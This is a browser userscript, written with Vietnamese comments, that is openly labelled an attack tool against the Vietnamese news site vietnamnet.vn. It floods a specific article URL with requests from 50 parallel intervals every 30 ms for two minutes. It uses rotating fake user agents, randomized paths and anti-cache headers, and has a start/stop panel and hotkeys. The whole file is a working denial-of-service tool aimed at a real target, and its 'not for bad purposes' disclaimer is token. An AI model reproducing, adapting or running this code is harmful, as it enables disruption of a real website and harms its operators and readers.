// ==UserScript==
// @name         VietnamNet Attack Tool
// @namespace    http://tampermonkey.net/
// @version      5.0
// @description  Tấn công VietnamNet - KHÔNG DÙNG VỚI MỤC ĐÍCH XẤU
// @author       palofsc
// @match        *://*/*
// @grant        none
// ==/UserScript==

(function() {
    'use strict';

    // ========== MỤC TIÊU ==========
    const TARGET_URL = "https://vietnamnet.vn/khanh-hoa-duoc-tach-ra-tu-tinh-nao-2350012.html";
    const THREADS = 50;
    const DURATION_SEC = 120;
    const REQUEST_INTERVAL_MS = 30;

    // ========== USER-AGENT GIẢ ==========
    const USER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; SM-S921B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.230 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.2210.77",
        "curl/8.5.0",
        "Wget/1.21.4"
    ];

    // ========== TẠO URL NGẪU NHIÊN ==========
    function randomURL() {
        const chars = "abcdefghijklmnopqrstuvwxyz0123456789";
        let path = "/";
        for (let i = 0; i < 8; i++) {
            path += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        let query = "?";
        for (let i = 0; i < 5; i++) {
            if (i > 0) query += "&";
            query += String.fromCharCode(97 + Math.floor(Math.random() * 5));
            query += "=";
            query += Math.floor(Math.random() * 9999) + 1;
        }
        return path + query;
    }

    // ========== GỬI REQUEST ==========
    function sendRequest() {
        if (!running) return;
        const url = TARGET_URL + randomURL();
        const ua = USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];
        fetch(url, {
            method: 'GET',
            headers: {
                'User-Agent': ua,
                'Accept': '*/*',
                'Accept-Encoding': 'gzip, deflate, br',
                'Connection': 'keep-alive',
                'Cache-Control': 'no-cache, no-store, must-revalidate',
                'Pragma': 'no-cache'
            },
            cache: 'no-store',
            referrerPolicy: 'no-referrer',
            mode: 'no-cors'
        }).catch(() => {});
    }

    // ========== BIẾN ĐIỀU KHIỂN ==========
    let running = false;
    let intervalIds = [];
    let totalSent = 0;
    let startTime = Date.now();

    // ========== PANEL ĐIỀU KHIỂN ==========
    function createPanel() {
        const panel = document.createElement("div");
        panel.id = "attackPanel";
        panel.style.cssText = `
            position: fixed; bottom: 20px; right: 20px; z-index: 99999;
            background: #0a0a0a; color: #00ff00; padding: 16px; border-radius: 12px;
            font-family: 'Courier New', monospace; font-size: 13px;
            border: 2px solid #00ff00; box-shadow: 0 0 25px rgba(0,255,0,0.4);
            min-width: 220px; backdrop-filter: blur(4px);
        `;
        panel.innerHTML = `
            <div style="font-weight:bold;text-align:center;font-size:16px;color:#00ff00;margin-bottom:8px;">🔥 ATTACK CTL</div>
            <div style="color:#ff4444;font-size:11px;text-align:center;margin-bottom:8px;word-break:break-all;">🎯 vietnamnet.vn</div>
            <button id="btnStart" style="width:100%;background:#00aa00;color:#000;border:none;padding:8px;border-radius:6px;font-weight:bold;cursor:pointer;margin-bottom:5px;">▶ START</button>
            <button id="btnStop" style="width:100%;background:#cc0000;color:#fff;border:none;padding:8px;border-radius:6px;font-weight:bold;cursor:pointer;margin-bottom:5px;">⏹ STOP</button>
            <button id="btnStatus" style="width:100%;background:#0066cc;color:#fff;border:none;padding:8px;border-radius:6px;font-weight:bold;cursor:pointer;margin-bottom:5px;">⟳ STATUS</button>
            <div id="statusDisplay" style="color:#00ff00;font-size:12px;text-align:center;margin-top:6px;">● IDLE</div>
        `;
        document.body.appendChild(panel);

        document.getElementById("btnStart").addEventListener("click", startAttack);
        document.getElementById("btnStop").addEventListener("click", stopAttack);
        document.getElementById("btnStatus").addEventListener("click", showStatus);
    }

    // ========== KHỞI ĐỘNG ==========
    function startAttack() {
        if (running) {
            alert("⚠️ Đang chạy rồi!");
            return;
        }
        running = true;
        totalSent = 0;
        startTime = Date.now();
        intervalIds = [];

        for (let i = 0; i < THREADS; i++) {
            const id = setInterval(() => {
                sendRequest();
                totalSent++;
            }, REQUEST_INTERVAL_MS);
            intervalIds.push(id);
        }

        document.getElementById("statusDisplay").innerHTML = `▶ RUNNING | ${THREADS} threads | 0s`;
        console.log(`[+] Tấn công VietnamNet: ${THREADS} luồng, ${DURATION_SEC}s`);

        setTimeout(() => {
            if (running) stopAttack();
        }, DURATION_SEC * 1000);
    }

    // ========== DỪNG ==========
    function stopAttack() {
        if (!running) return;
        running = false;
        intervalIds.forEach(id => clearInterval(id));
        intervalIds = [];
        document.getElementById("statusDisplay").innerHTML = `⏹ STOPPED | ${totalSent} requests`;
        console.log(`[+] Dừng. Tổng request: ${totalSent}`);
    }

    // ========== TRẠNG THÁI ==========
    function showStatus() {
        const elapsed = Math.floor((Date.now() - startTime) / 1000);
        const status = running ? `▶ RUNNING (${elapsed}s)` : `⏹ STOPPED`;
        document.getElementById("statusDisplay").innerHTML = `${status} | ${totalSent} req`;
        console.log(`[*] Status: ${status}, Total: ${totalSent}`);
    }

    // ========== PHÍM TẮT ==========
    document.addEventListener("keydown", function(e) {
        if (e.key === "F1") { e.preventDefault(); startAttack(); }
        if (e.key === "F2") { e.preventDefault(); stopAttack(); }
        if (e.key === "F3") { e.preventDefault(); showStatus(); }
    });

    // ========== KHỞI TẠO ==========
    window.addEventListener("load", function() {
        setTimeout(createPanel, 500);
        console.log("[*] VietnamNet Attack Tool loaded. F1=Start, F2=Stop, F3=Status");
    });

})();
